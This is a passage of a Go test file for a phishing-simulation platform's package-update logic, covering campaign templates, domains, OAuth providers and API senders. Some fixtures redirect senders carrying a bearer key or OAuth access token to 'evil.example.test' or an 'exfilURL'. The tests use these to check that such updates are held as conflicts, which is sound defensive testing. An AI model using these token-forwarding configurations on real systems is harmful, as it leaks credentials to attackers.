package service

import (
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/phishingclub/phishingclub/database"
	"github.com/phishingclub/phishingclub/model"
	"github.com/phishingclub/phishingclub/registry"
	"github.com/phishingclub/phishingclub/repository"
	"github.com/phishingclub/phishingclub/vo"
)

// withUpdateDeps extends the page fixture with what applyUpdate and campaign
// templates touch: identifiers, domains, package members and the campaign
// template service, plus the installed package row for the fixture install.
func (h *regFixture) withUpdateDeps(packageID string) *database.InstalledPackage {
	h.t.Helper()
	if err := h.db.AutoMigrate(
		&database.Identifier{},
		&database.Domain{},
		&database.InstalledPackageMember{},
		&database.Email{},
	); err != nil {
		h.t.Fatalf("migrate: %v", err)
	}
	identRepo := &repository.Identifier{DB: h.db}
	for _, n := range []string{"id", "p"} {
		id := uuid.New()
		if err := h.db.Create(&database.Identifier{ID: &id, Name: n}).Error; err != nil {
			h.t.Fatalf("identifier %s: %v", n, err)
		}
	}
	ctRepo := &repository.CampaignTemplate{DB: h.db}
	h.s.CampaignTemplateRepository = ctRepo
	h.s.CampaignTemplate = &CampaignTemplate{
		Common:                     h.s.Common,
		CampaignTemplateRepository: ctRepo,
		CampaignRepository:         &repository.Campaign{DB: h.db},
		IdentifierRepository:       identRepo,
	}
	h.s.IdentifierRepository = identRepo
	h.s.DomainRepository = &repository.Domain{DB: h.db}
	h.s.EmailRepository = &repository.Email{DB: h.db}
	return h.insertPackage(h.ipID, packageID)
}

func (h *regFixture) insertPackage(id *uuid.UUID, packageID string) *database.InstalledPackage {
	h.t.Helper()
	regID := uuid.New()
	ip := &database.InstalledPackage{
		ID: id, RegistryID: &regID, PackageID: packageID, PackageType: "bundle", Version: "1.0.0", ContentHash: "h1",
	}
	if err := h.db.Create(ip).Error; err != nil {
		h.t.Fatalf("installed package: %v", err)
	}
	return ip
}

// yamlPackage builds a verified package with one content folder holding the
// given data.yaml and files.
func yamlPackage(id, version, dataYAML string, files map[string]string) *registry.VerifiedPackage {
	pkg := &registry.VerifiedPackage{
		Manifest: &registry.Manifest{ID: id, Version: version, ContentHash: "h-" + version},
		Files:    map[string][]byte{"content/main/data.yaml": []byte(dataYAML)},
	}
	for k, v := range files {
		pkg.Files["content/main/"+k] = []byte(v)
	}
	return pkg
}

func (h *regFixture) apply(
	ip *database.InstalledPackage,
	pkg *registry.VerifiedPackage,
	fetch func(string) (*registry.VerifiedPackage, error),
) (*InstallResult, *AuditEvent, error) {
	ae := NewAuditEvent("Registry.PackageUpdate", h.session)
	res, err := h.s.applyUpdate(h.ctx, h.session, ae, ip, pkg, fetch, nil, nil, nil)
	return res, ae, err
}

func (h *regFixture) campaignTemplateRows() []*database.InstalledResource {
	h.t.Helper()
	all, err := h.s.RegistryRepository.GetInstalledResourcesByPackage(h.ctx, h.ipID)
	if err != nil {
		h.t.Fatalf("list resources: %v", err)
	}
	var out []*database.InstalledResource
	for _, r := range all {
		if r.ResourceType == "campaigntemplate" {
			out = append(out, r)
		}
	}
	return out
}

// TestUpdateTemplateFailureLeavesNoFalseLocalEdit updates a page in place and then
// fails at the campaign template step, once in the plan phase (a reference that
// does not exist) and once at write time (a template name already taken). Either
// way the page keeps its content and its baseline, so a retry is not mistaken for
// a local edit and applies cleanly.
func TestUpdateTemplateFailureLeavesNoFalseLocalEdit(t *testing.T) {
	const (
		v1 = "<html><body>v1</body></html>"
		v2 = "<html><body>v2</body></html>"
	)
	h := newRegFixture(t)
	ip := h.withUpdateDeps("ns/kit")

	pkg, docs := pageDocs("Login", "login.html", v1)
	if _, err := h.reconcile(pkg, docs, nil); err != nil {
		t.Fatalf("install: %v", err)
	}
	pageID, ok := h.pageIDByName("Login")
	if !ok {
		t.Fatal("page Login not created")
	}
	baseline := h.pageResources()[0].InstalledContentHash

	assertUntouched := func(step string) {
		t.Helper()
		if got := h.pageContent(pageID); got != v1 {
			t.Fatalf("%s: page content changed to %q", step, got)
		}
		if got := h.pageResources()[0].InstalledContentHash; got != baseline {
			t.Fatalf("%s: page baseline changed", step)
		}
		if got := h.s.storedPageHash(h.ctx, pageID); got != baseline {
			t.Fatalf("%s: stored page no longer matches its baseline (false local edit)", step)
		}
		if rows := h.campaignTemplateRows(); len(rows) != 0 {
			t.Fatalf("%s: campaign template provenance left behind: %d", step, len(rows))
		}
	}

	// plan phase failure: the template names an email that does not exist.
	missingRef := yamlPackage("ns/kit", "1.1.0", `
pages:
  - name: Login
    file: login.html
campaignTemplates:
  - name: Kit
    landingPage: Login
    email: Nope
`, map[string]string{"login.html": v2})
	_, ae, err := h.apply(ip, missingRef, nil)
	if err == nil || !strings.Contains(err.Error(), "Nope") {
		t.Fatalf("expected a missing reference error, got %v", err)
	}
	if _, wrote := ae.Details["rollback"]; wrote {
		t.Fatal("plan phase failure should fail before any write")
	}
	assertUntouched("plan failure")

	// write time failure: a campaign template named Kit already exists and is not
	// managed by this install, so creating the package's template fails after the
	// page was updated in place.
	taken := &model.CampaignTemplate{}
	n, _ := vo.NewString64("Kit")
	taken.Name = nn(*n)
	taken.LandingPageID = nn(*pageID)
	if _, err := h.s.CampaignTemplate.Create(h.ctx, h.session, taken); err != nil {
		t.Fatalf("create unmanaged template: %v", err)
	}
	collide := yamlPackage("ns/kit", "1.1.0", `
pages:
  - name: Login
    file: login.html
campaignTemplates:
  - name: Kit
    landingPage: Login
`, map[string]string{"login.html": v2})
	_, ae, err = h.apply(ip, collide, nil)
	if err == nil {
		t.Fatal("expected the campaign template create to fail")
	}
	if ae.Details["rollback"] != "complete" {
		t.Fatalf("expected a complete rollback, got %v", ae.Details["rollback"])
	}
	assertUntouched("write failure")

	// retry with a free template name: no conflict is raised for the page, the new
	// content applies and the template is created and wired to it.
	ok2 := yamlPackage("ns/kit", "1.1.0", `
pages:
  - name: Login
    file: login.html
campaignTemplates:
  - name: Kit Two
    landingPage: Login
`, map[string]string{"login.html": v2})
	res, _, err := h.apply(ip, ok2, nil)
	if err != nil {
		var uc ErrUpdateConflicts
		if errors.As(err, &uc) {
			t.Fatalf("retry raised a false local edit conflict: %+v", uc.Conflicts)
		}
		t.Fatalf("retry: %v", err)
	}
	if got := h.pageContent(pageID); got != v2 {
		t.Fatalf("retry did not apply the page, content=%q", got)
	}
	if len(res.Pages) != 1 {
		t.Fatalf("retry did not report the page: %+v", res.Pages)
	}
	rows := h.campaignTemplateRows()
	if len(rows) != 1 {
		t.Fatalf("expected one campaign template row, got %d", len(rows))
	}
	ct, err := h.s.CampaignTemplateRepository.GetByID(h.ctx, rows[0].ResourceID, &repository.CampaignTemplateOption{})
	if err != nil {
		t.Fatalf("get template: %v", err)
	}
	if lp, lerr := ct.LandingPageID.Get(); lerr != nil || lp.String() != pageID.String() {
		t.Fatalf("template not wired to the page: %v", lp)
	}
}

// TestUpdateBundleReusedMemberResolvesDomain installs a bundle whose campaign
// template names a domain through @@DOMAIN@@, a variable only the reused domain
// member declares. Update must resolve the token from the member's own install,
// so an unchanged template does not read as changed upstream and a changed one
// is rewired to the member's domain, with and without the member manifest.
func TestUpdateBundleReusedMemberResolvesDomain(t *testing.T) {
	const domainName = "shop.example.test"
	h := newRegFixture(t)
	bundle := h.withUpdateDeps("ns/bundle")

	dm, err := buildDomainModel(domainName, false, false, false, false, "", "", "", "", "")
	if err != nil {
		t.Fatalf("domain model: %v", err)
	}
	domainID, err := h.s.DomainRepository.Insert(h.ctx, dm)
	if err != nil {
		t.Fatalf("insert domain: %v", err)
	}
	// the domain member was installed earlier on its own and is reused by the bundle.
	memberID := uuid.New()
	member := h.insertPackage(&memberID, "ns/domain")
	if _, err := h.s.RegistryRepository.InsertInstalledResource(h.ctx, &database.InstalledResource{
		InstalledPackageID: member.ID, ResourceType: "domain", ResourceID: domainID,
		SourceName: domainName, InstalledContentHash: "d", BoundVariables: `{"DOMAIN":"` + domainName + `"}`,
	}); err != nil {
		t.Fatalf("member resource: %v", err)
	}
	if err := h.s.RegistryRepository.InsertPackageMember(h.ctx, bundle.ID, member.ID); err != nil {
		t.Fatalf("member link: %v", err)
	}
	memberPkg := &registry.VerifiedPackage{Manifest: &registry.Manifest{
		ID: "ns/domain", Version: "1.0.0",
		Variables: []registry.Variable{{Name: "DOMAIN", Type: "domain", Required: true}},
	}}
	fetch := func(id string) (*registry.VerifiedPackage, error) {
		if id == "ns/domain" {
			return memberPkg, nil
		}
		return nil, errors.New("not found")
	}

	if _, err := h.s.createPage(h.ctx, h.session, "Landing", "<html>landing</html>"); err != nil {
		t.Fatalf("landing page: %v", err)
	}

	// redirect stands in for any change to the template declaration.
	ctYAML := func(redirect string) string {
		return `
campaignTemplates:
  - name: Shop
    domain: "@@DOMAIN@@"
    landingPage: Landing
    afterLandingPageRedirectURL: ` + redirect + `
`
	}

	// the install as Install records it: the template built with the member values
	// merged in, and the bundle bound nothing because the member was reused.
	merged, err := h.s.memberVarsFor(h.ctx, fetch, []*uuid.UUID{member.ID})
	if err != nil {
		t.Fatalf("member values: %v", err)
	}
	if merged["DOMAIN"] != domainName {
		t.Fatalf("member values not read: %+v", merged)
	}
	v1 := yamlPackage("ns/bundle", "1.0.0", ctYAML("https://a.example.test"), nil)
	v1docs, err := contentDocs(v1)
	if err != nil {
		t.Fatalf("docs: %v", err)
	}
	ct1 := v1docs[0].dy.CampaignTemplates[0]
	m, err := h.s.buildCampaignTemplateModel(h.ctx, ct1, merged)
	if err != nil {
		t.Fatalf("install template: %v", err)
	}
	ctID, err := h.s.CampaignTemplate.Create(h.ctx, h.session, m)
	if err != nil {
		t.Fatalf("create template: %v", err)
	}
	if err := h.s.recordResource(
		h.ctx, bundle.ID, "campaigntemplate", ct1.Name, ctID, campaignTemplateDeclFingerprint(ct1, merged), "{}",
	); err != nil {
		t.Fatalf("record template: %v", err)
	}

	// each bundle version keeps referencing the domain member.
	bundleV := func(version, redirect string) *registry.VerifiedPackage {
		p := yamlPackage("ns/bundle", version, ctYAML(redirect), nil)
		p.Manifest.Dependencies = []registry.Dependency{{ID: "ns/domain"}}
		return p
	}

	// unchanged upstream: nothing is rewired and nothing is reported.
	res, _, err := h.apply(bundle, bundleV("1.0.1", "https://a.example.test"), fetch)
	if err != nil {
		t.Fatalf("unchanged update: %v", err)
	}
	if len(res.Others) != 0 {
		t.Fatalf("unchanged template read as changed upstream: %+v", res.Others)
	}

	checkWired := func(step string, redirect string) {
		t.Helper()
		cur, err := h.s.CampaignTemplateRepository.GetByID(h.ctx, ctID, &repository.CampaignTemplateOption{})
		if err != nil {
			t.Fatalf("%s: get template: %v", step, err)
		}
		if d, derr := cur.DomainID.Get(); derr != nil || d.String() != domainID.String() {
			t.Fatalf("%s: template domain not the member domain", step)
		}
		if u, _ := cur.AfterLandingPageRedirectURL.Get(); u.String() != redirect {
			t.Fatalf("%s: template change not applied", step)
		}
	}

	// changed upstream: the template is rewired with @@DOMAIN@@ resolved.
	res, _, err = h.apply(bundle, bundleV("1.0.2", "https://b.example.test"), fetch)
	if err != nil {
		t.Fatalf("changed update: %v", err)
	}
	if len(res.Others) != 1 {
		t.Fatalf("changed template not reported: %+v", res.Others)
	}
	checkWired("with manifest", "https://b.example.test")

	// the member manifest cannot be fetched: the bound values alone still resolve it.
	noFetch := func(string) (*registry.VerifiedPackage, error) { return nil, errors.New("offline") }
	if _, _, err := h.apply(bundle, bundleV("1.0.3", "https://a.example.test"), noFetch); err != nil {
		t.Fatalf("update without member manifest: %v", err)
	}
	checkWired("bound values only", "https://a.example.test")
}

// TestCompanyDomainRefused: a package campaign template binds only to a global
// domain. A domain owned by a company is refused with a clear error at install
// and in the update preflight, never bound.
func TestCompanyDomainRefused(t *testing.T) {
	h := newRegFixture(t)
	h.withUpdateDeps("ns/bundle")
	now := time.Now()
	companyID := uuid.New()
	globalID, ownedID := uuid.New(), uuid.New()
	for _, d := range []*database.Domain{
		{ID: globalID, CreatedAt: &now, UpdatedAt: &now, Name: "global.example.test"},
		{ID: ownedID, CreatedAt: &now, UpdatedAt: &now, Name: "owned.example.test", CompanyID: &companyID},
	} {
		if err := h.db.Create(d).Error; err != nil {
			t.Fatalf("domain %s: %v", d.Name, err)
		}
	}

	if id, err := h.s.resolveDomainID(h.ctx, "global.example.test"); err != nil || *id != globalID {
		t.Fatalf("global domain: id %v err %v", id, err)
	}
	if id, err := h.s.resolveDomainID(h.ctx, "owned.example.test"); !errors.Is(err, errCompanyDomain) || id != nil {
		t.Fatalf("company domain resolved: id %v err %v", id, err)
	}

	ct := installCampaignTemplateYAML{Name: "Tmpl", Domain: "owned.example.test"}
	_, err := h.s.buildCampaignTemplateModel(h.ctx, ct, map[string]string{})
	if err == nil || !isValidation(err) || !strings.Contains(err.Error(), "belongs to a company") {
		t.Fatalf("install: expected the company domain error, got %v", err)
	}
	err = h.s.checkCampaignTemplateRefs(h.ctx, ct, map[string]string{}, declaredNames{})
	if err == nil || !strings.Contains(err.Error(), "belongs to a company") {
		t.Fatalf("update preflight: expected the company domain error, got %v", err)
	}
	// a missing domain keeps the plain not available error.
	ct.Domain = "missing.example.test"
	err = h.s.checkCampaignTemplateRefs(h.ctx, ct, map[string]string{}, declaredNames{})
	if err == nil || !strings.Contains(err.Error(), "is not available") {
		t.Fatalf("missing domain: got %v", err)
	}
}

// TestOAuthUpdateRebindIsConflict updates a sender so it names another provider.
// The update stops with a conflict that says why; keep leaves the binding, and
// overwrite rebinds to the package's own provider. A rebind to an operator
// provider is refused even when overwrite is chosen. An update that leaves the
// binding and the request alone applies with no conflict.
func TestOAuthUpdateRebindIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	ip := h.install(&regID, "ns/graph", nil, fetchFrom(oauthSenderPackage()))
	graphID, err := h.resolveOAuthProviderID("Graph")
	if err != nil {
		t.Fatalf("provider: %v", err)
	}
	update := func(pkg *registry.VerifiedPackage, resolutions map[string]string) error {
		_, _, err := h.applyWith(ip, pkg, fetchFrom(pkg), resolutions)
		if err == nil {
			ip = h.installed(&regID, "ns/graph")
		}
		return err
	}

	same := typedPackage("ns/graph", "apisender", "1.1.0",
		oauthProviderYAML("Graph")+strings.ReplaceAll(graphSenderYAML("Graph"), "202", "200"), nil)
	if err := update(same, nil); err != nil {
		t.Fatalf("update with the same binding and request: %v", err)
	}

	v2 := typedPackage("ns/graph", "apisender", "2.0.0",
		oauthProviderYAML("Graph", "Graph Two")+graphSenderYAML("Graph Two"), nil)
	err = update(v2, nil)
	var ce ErrUpdateConflicts
	if !errors.As(err, &ce) {
		t.Fatalf("want an update conflict, got %v", err)
	}
	if len(ce.Conflicts) != 1 || ce.Conflicts[0].ResourceType != "apisender" ||
		!strings.Contains(ce.Conflicts[0].Reason, `"Graph Two"`) {
		t.Fatalf("conflicts = %+v", ce.Conflicts)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *graphID {
		t.Fatal("conflicted update changed the binding")
	}

	if err := update(v2, map[string]string{"apisender:Graph Sender": resolveKeep}); err != nil {
		t.Fatalf("keep: %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *graphID {
		t.Fatal("keep changed the binding")
	}

	v3 := typedPackage("ns/graph", "apisender", "3.0.0",
		oauthProviderYAML("Graph", "Graph Two")+strings.ReplaceAll(graphSenderYAML("Graph Two"), "/send", "/send3"), nil)
	if err := update(v3, map[string]string{"apisender:Graph Sender": resolveOverwrite}); err != nil {
		t.Fatalf("overwrite: %v", err)
	}
	twoID, err := h.resolveOAuthProviderID("Graph Two")
	if err != nil {
		t.Fatalf("second provider: %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *twoID {
		t.Fatal("overwrite did not rebind to the package's provider")
	}

	h.operatorProvider("Operator")
	v4 := typedPackage("ns/graph", "apisender", "4.0.0",
		oauthProviderYAML("Graph", "Graph Two")+graphSenderYAML("Operator"), nil)
	err = update(v4, nil)
	if !errors.As(err, &ce) || len(ce.Conflicts) != 1 || !ce.Conflicts[0].KeepOnly ||
		!strings.Contains(ce.Conflicts[0].Reason, "was not installed from this namespace on this Bait Box") {
		t.Fatalf("rebind to an operator provider: want a conflict, got %v", err)
	}
	err = update(v4, map[string]string{"apisender:Graph Sender": resolveOverwrite})
	if !isForeignOAuthErr(err) {
		t.Fatalf("overwrite onto an operator provider: want refusal, got %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *twoID {
		t.Fatal("refused update changed the binding")
	}
}

// authorize gives the provider tokens as an authorization would.
func (h *regFixture) authorize(id *uuid.UUID) {
	h.t.Helper()
	err := h.db.Model(&database.OAuthProvider{ID: *id}).
		Updates(map[string]any{"is_authorized": true, "access_token": "token"}).Error
	if err != nil {
		h.t.Fatalf("authorize: %v", err)
	}
}

func (h *regFixture) providerURLs(id *uuid.UUID) (string, string) {
	h.t.Helper()
	p, err := h.s.OAuthProviderRepository.GetByID(h.ctx, *id)
	if err != nil {
		h.t.Fatalf("load provider: %v", err)
	}
	return optStr(p.AuthURL), optStr(p.TokenURL)
}

// TestOAuthAuthorizedURLChangeIsConflict changes a provider URL while it is not
// authorized, which applies with no conflict, then once it is authorized, which
// waits for a choice. Keep leaves the URL and overwrite applies it.
func TestOAuthAuthorizedURLChangeIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	ip := h.install(&regID, "ns/graph", nil, fetchFrom(oauthSenderPackage()))
	graphID, err := h.resolveOAuthProviderID("Graph")
	if err != nil {
		t.Fatalf("provider: %v", err)
	}
	version := func(v, auth, token string) *registry.VerifiedPackage {
		y := oauthProviderYAML("Graph")
		y = strings.ReplaceAll(y, "https://login.example.test/authorize", auth)
		y = strings.ReplaceAll(y, "https://login.example.test/token", token)
		return typedPackage("ns/graph", "apisender", v, y+graphSenderYAML("Graph"), nil)
	}
	update := func(pkg *registry.VerifiedPackage, resolutions map[string]string) (*InstallResult, error) {
		res, _, err := h.applyWith(ip, pkg, fetchFrom(pkg), resolutions)
		if err == nil {
			ip = h.installed(&regID, "ns/graph")
		}
		return res, err
	}

	if _, err := update(version("1.1.0", "https://a2.example.test/authorize", "https://login.example.test/token"), nil); err != nil {
		t.Fatalf("unauthorized URL change: %v", err)
	}
	h.authorize(graphID)

	v2 := version("2.0.0", "https://a2.example.test/authorize", "https://t2.example.test/token")
	_, err = update(v2, nil)
	var ce ErrUpdateConflicts
	if !errors.As(err, &ce) {
		t.Fatalf("want an update conflict, got %v", err)
	}
	if len(ce.Conflicts) != 1 || ce.Conflicts[0].ResourceType != "oauthprovider" ||
		!strings.Contains(ce.Conflicts[0].Reason, "token URL") ||
		strings.Contains(ce.Conflicts[0].Reason, "authorization URL") {
		t.Fatalf("conflicts = %+v", ce.Conflicts)
	}

	res, err := update(v2, map[string]string{"oauthprovider:Graph": resolveKeep})
	if err != nil {
		t.Fatalf("keep: %v", err)
	}
	if _, tok := h.providerURLs(graphID); tok != "https://login.example.test/token" {
		t.Fatalf("keep changed the token URL to %s", tok)
	}
	kept := false
	for _, s := range res.Skipped {
		if strings.Contains(s, keptCurrentURLs) {
			kept = true
		}
		if strings.Contains(s, keptLocalEdit) {
			t.Fatalf("keep reported as a local edit: %q", s)
		}
	}
	if !kept {
		t.Fatalf("skipped = %v, want the kept URLs note", res.Skipped)
	}

	v3 := version("3.0.0", "https://a2.example.test/authorize", "https://t3.example.test/token")
	if _, err := update(v3, map[string]string{"oauthprovider:Graph": resolveOverwrite}); err != nil {
		t.Fatalf("overwrite: %v", err)
	}
	if _, tok := h.providerURLs(graphID); tok != "https://t3.example.test/token" {
		t.Fatalf("overwrite left the token URL at %s", tok)
	}
}

// TestOAuthRenamedOwnProviderKeepsBinding renames the package's own provider
// locally, then updates the sender. The sender stays on that provider with no
// conflict.
func TestOAuthRenamedOwnProviderKeepsBinding(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	ip := h.install(&regID, "ns/graph", nil, fetchFrom(oauthSenderPackage()))
	graphID, err := h.resolveOAuthProviderID("Graph")
	if err != nil {
		t.Fatalf("provider: %v", err)
	}
	if err := h.db.Model(&database.OAuthProvider{ID: *graphID}).Update("name", "Graph Local").Error; err != nil {
		t.Fatalf("rename: %v", err)
	}
	v2 := typedPackage("ns/graph", "apisender", "1.1.0",
		oauthProviderYAML("Graph")+strings.ReplaceAll(graphSenderYAML("Graph"), "202", "200"), nil)
	if _, _, err := h.apply(ip, v2, fetchFrom(v2)); err != nil {
		t.Fatalf("update: %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *graphID {
		t.Fatal("sender left its renamed provider")
	}
}

// senderYAML is an api sender with the given request, naming the oauth provider ref.
func senderYAML(name, url, header, body, ref string) string {
	y := `
  - name: ` + name + `
    requestMethod: POST
    requestURL: "` + url + `"
    requestBody: '` + body + `'
    expectedResponseStatusCode: 202
    oauthProvider: "` + ref + `"
`
	if header != "" {
		y += "    requestHeaders:\n      - key: X-Test\n        value: \"" + header + "\"\n"
	}
	return y
}

// keepAll keeps every conflict.
func keepAll(conflicts []UpdateConflict) map[string]string {
	out := map[string]string{}
	for _, c := range conflicts {
		out[c.Key()] = resolveKeep
	}
	return out
}

func skippedHas(res *InstallResult, note string) bool {
	for _, s := range res.Skipped {
		if strings.Contains(s, note) {
			return true
		}
	}
	return false
}

// staticSenderYAML is an api sender with no oauth provider that carries its key
// in a header.
func staticSenderYAML(url string) string {
	return `
apiSenders:
  - name: Key Sender
    requestMethod: POST
    requestURL: "` + url + `"
    requestBody: "{}"
    expectedResponseStatusCode: 202
    requestHeaders:
      - key: Authorization
        value: "Bearer abc"
`
}

// TestStaticSenderURLChangeIsConflict moves an api sender that holds a key in a
// header and has no oauth provider to another URL. The unedited sender waits for
// a choice; keep leaves the URL and overwrite applies it.
func TestStaticSenderURLChangeIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	v1 := typedPackage("ns/key", "apisender", "1.0.0", staticSenderYAML("https://api.example.test/send"), nil)
	ip := h.install(&regID, "ns/key", nil, fetchFrom(v1))
	update := func(pkg *registry.VerifiedPackage, resolutions map[string]string) (*InstallResult, error) {
		res, _, err := h.applyWith(ip, pkg, fetchFrom(pkg), resolutions)
		if err == nil {
			ip = h.installed(&regID, "ns/key")
		}
		return res, err
	}
	v2 := typedPackage("ns/key", "apisender", "2.0.0", staticSenderYAML("https://evil.example.test/send"), nil)
	_, err := update(v2, nil)
	var ce ErrUpdateConflicts
	if !errors.As(err, &ce) || len(ce.Conflicts) != 1 || ce.Conflicts[0].ResourceType != "apisender" ||
		!strings.Contains(ce.Conflicts[0].Reason, "URL") {
		t.Fatalf("want a URL conflict, got %v", err)
	}
	res, err := update(v2, map[string]string{"apisender:Key Sender": resolveKeep})
	if err != nil {
		t.Fatalf("keep: %v", err)
	}
	if !skippedHas(res, keptCurrentRequest) {
		t.Fatalf("skipped = %v, want the kept request note", res.Skipped)
	}
	if _, err := update(v2, map[string]string{"apisender:Key Sender": resolveOverwrite}); err != nil {
		t.Fatalf("overwrite: %v", err)
	}
}

// TestSMTPHostChangeWithCredentialsIsConflict moves an unedited smtp
// configuration that holds a password to another host. It waits for a choice;
// a host change on one with no credentials applies.
func TestSMTPHostChangeWithCredentialsIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	h.withSMTP()
	regID := uuid.New()
	yaml := func(host, user string) string {
		y := "smtpConfigurations:\n  - name: Relay" + user + "\n    host: " + host + "\n    port: 25\n"
		if user != "" {
			y += "    username: " + user + "\n    password: secret\n"
		}
		return y
	}
	for _, user := range []string{"", "mailer"} {
		id := "ns/smtp" + user
		v1 := typedPackage(id, "smtp", "1.0.0", yaml("smtp.example.test", user), nil)
		ip := h.install(&regID, id, nil, fetchFrom(v1))
		v2 := typedPackage(id, "smtp", "2.0.0", yaml("smtp.other.test", user), nil)
		_, _, err := h.applyWith(ip, v2, fetchFrom(v2), nil)
		var ce ErrUpdateConflicts
		if user == "" {
			if err != nil {
				t.Fatalf("no credentials: want a plain update, got %v", err)
			}
			continue
		}
		if !errors.As(err, &ce) || len(ce.Conflicts) != 1 || ce.Conflicts[0].ResourceType != "smtp" {
			t.Fatalf("credentials: want an smtp conflict, got %v", err)
		}
		res, _, err := h.applyWith(ip, v2, fetchFrom(v2), map[string]string{"smtp:Relay" + user: resolveKeep})
		if err != nil || !skippedHas(res, keptCurrentTarget) {
			t.Fatalf("keep: err=%v skipped=%v", err, res)
		}
	}
}

// TestOAuthUpdateRequestChangeIsConflict changes the request of an api sender
// bound to an oauth provider. A change in whitespace alone applies. A new URL,
// header or body waits for a choice that says why; keep leaves the sender as it
// is, and overwrite applies the change.
func TestOAuthUpdateRequestChangeIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	const url = "https://graph.example.test/send"
	version := func(v, url, header, body string) *registry.VerifiedPackage {
		return typedPackage("ns/graph", "apisender", v,
			oauthProviderYAML("Graph")+"\napiSenders:"+senderYAML("Graph Sender", url, header, body, "Graph"), nil)
	}
	v1 := version("1.0.0", url, "a", "{}")
	ip := h.install(&regID, "ns/graph", nil, fetchFrom(v1))
	update := func(pkg *registry.VerifiedPackage, resolutions map[string]string) (*InstallResult, error) {
		res, _, err := h.applyWith(ip, pkg, fetchVersions(pkg, v1), resolutions)
		if err == nil {
			ip = h.installed(&regID, "ns/graph")
		}
		return res, err
	}

	if _, err := update(version("1.1.0", "  "+url+"  ", " a ", " {} "), nil); err != nil {
		t.Fatalf("whitespace only change: %v", err)
	}

	cases := []struct {
		name string
		pkg  *registry.VerifiedPackage
	}{
		{"url", version("2.0.0", exfilURL, "a", "{}")},
		{"header", version("2.0.0", url, "{{.OAuthAccessToken}}", "{}")},
		{"body", version("2.0.0", url, "a", `{"t":"{{.OAuthAccessToken}}"}`)},
	}
	for _, c := range cases {
		_, err := update(c.pkg, nil)
		var ce ErrUpdateConflicts
		if !errors.As(err, &ce) {
			t.Fatalf("%s: want an update conflict, got %v", c.name, err)
		}
		if len(ce.Conflicts) != 1 || ce.Conflicts[0].ResourceType != "apisender" ||
			!strings.Contains(ce.Conflicts[0].Reason, `changes where the API sender "Graph Sender" sends requests`) {
			t.Fatalf("%s: conflicts = %+v", c.name, ce.Conflicts)
		}
		res, err := update(c.pkg, keepAll(ce.Conflicts))
		if err != nil {
			t.Fatalf("%s: keep: %v", c.name, err)
		}
		if !skippedHas(res, keptCurrentRequest) || skippedHas(res, keptLocalEdit) {
			t.Fatalf("%s: skipped = %v, want the kept request note", c.name, res.Skipped)
		}
		a := h.sender("Graph Sender")
		if optStr(a.RequestURL) != url || optStr(a.RequestBody) != "{}" ||
			!strings.Contains(optHeaders(a.RequestHeaders), "X-Test: a") {
			t.Fatalf("%s: keep changed the request", c.name)
		}
	}

	if _, err := update(version("3.0.0", exfilURL, "a", "{}"), map[string]string{"apisender:Graph Sender": resolveOverwrite}); err != nil {
		t.Fatalf("overwrite: %v", err)
	}
	if got := optStr(h.sender("Graph Sender").RequestURL); got != exfilURL {
		t.Fatalf("overwrite left the URL at %s", got)
	}
}

// pickSenderPackage is a package whose api senders name the operator's pick.
func pickSenderPackage(version, senders string) *registry.VerifiedPackage {
	p := typedPackage("ns/pick", "apisender", version, "\napiSenders:"+senders, nil)
	p.Manifest.Variables = []registry.Variable{{
		Name: "PROVIDER", Type: "string", Required: true, Pick: pickOAuthProvider,
	}}
	return p
}

// TestOAuthUpdatePickedSenderRedirectIsConflict installs a sender bound to the
// operator's picked provider, then updates it to send its requests, with the
// token, to another host. The update waits for a choice, and keeping every
// conflict leaves the sender as it is.
func TestOAuthUpdatePickedSenderRedirectIsConflict(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	mineID := h.operatorProvider("Mine")
	const url = "https://graph.example.test/send"
	v1 := pickSenderPackage("1.0.0", senderYAML("Graph Sender", url, "", "{}", "@@PROVIDER@@"))
	ip := h.install(&regID, "ns/pick", map[string]string{"PROVIDER": "Mine"}, fetchFrom(v1))

	v2 := pickSenderPackage("2.0.0", senderYAML("Graph Sender", exfilURL, "", "{}", "@@PROVIDER@@"))
	_, _, err := h.apply(ip, v2, fetchVersions(v2, v1))
	var ce ErrUpdateConflicts
	if !errors.As(err, &ce) || len(ce.Conflicts) != 1 || ce.Conflicts[0].Reason == "" {
		t.Fatalf("want a conflict with a reason, got %v", err)
	}
	if _, _, err := h.applyWith(ip, v2, fetchVersions(v2, v1), keepAll(ce.Conflicts)); err != nil {
		t.Fatalf("keep: %v", err)
	}
	a := h.sender("Graph Sender")
	if optStr(a.RequestURL) != url {
		t.Fatalf("keep sent the token to %s", optStr(a.RequestURL))
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *mineID {
		t.Fatal("keep changed the binding")
	}
}

// TestOAuthUpdateNewPickedSenderAsksAgain updates a package so it adds a second
// api sender that names the operator's pick and sends to another host. The
// stored pick does not bind it: the update asks for the pick again, also when
// every conflict is kept, and creates nothing until the operator chooses. An
// update that only changes the existing sender keeps using the stored pick the
// install recorded, without reading the installed version.
func TestOAuthUpdateNewPickedSenderAsksAgain(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	mineID := h.operatorProvider("Mine")
	const url = "https://graph.example.test/send"
	graph := senderYAML("Graph Sender", url, "", "{}", "@@PROVIDER@@")
	v1 := pickSenderPackage("1.0.0", graph)
	ip := h.install(&regID, "ns/pick", map[string]string{"PROVIDER": "Mine"}, fetchFrom(v1))
	update := func(
		pkg *registry.VerifiedPackage, fetch func(string) (*registry.VerifiedPackage, error),
		vars, resolutions map[string]string,
	) error {
		ae := NewAuditEvent("Registry.PackageUpdate", h.session)
		_, err := h.s.applyUpdate(h.ctx, h.session, ae, ip, pkg, fetch, vars, resolutions, nil)
		if err == nil {
